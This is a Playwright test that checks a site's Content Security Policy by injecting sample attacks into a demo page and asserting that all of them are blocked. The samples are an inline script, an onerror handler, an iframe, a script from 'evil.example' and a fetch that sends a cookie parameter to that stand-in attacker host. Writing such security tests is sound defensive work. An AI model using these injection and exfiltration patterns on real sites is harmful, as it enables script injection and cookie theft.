import { expect, test } from '@playwright/test';

// The other tests here fail when the policy blocks something the site needs. This one checks that it blocks the rest.
test('a script that somebody sneaks into a page does not run, and can’t send anything away', async ({ page }) => {
  await page.route('https://evil.example/**', route => route.fulfill({ body: 'window.stolen = "file"', contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' } }));
  await page.goto('/demo');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  const result = await page.evaluate(async () => {
    const blocked = [];
    document.addEventListener('securitypolicyviolation', event => blocked.push(event.effectiveDirective));
    const add = (name, fields) => document.body.append(Object.assign(document.createElement(name), fields));
    add('script', { textContent: 'window.stolen = "inline"' });
    add('script', { src: 'https://evil.example/steal.js' });
    add('div', { innerHTML: '<img src="/nothing" onerror="window.stolen = \'handler\'">' });
    add('iframe', { src: 'https://evil.example/' });
    const sent = await fetch('https://evil.example/?cookie=1').then(() => true, () => false);
    await new Promise(resolve => setTimeout(resolve, 500));
    return { stolen: window.stolen ?? null, sent, blocked: [...new Set(blocked)].sort() };
  });
  expect(result).toEqual({ stolen: null, sent: false, blocked: ['connect-src', 'frame-src', 'script-src-attr', 'script-src-elem'] });
});
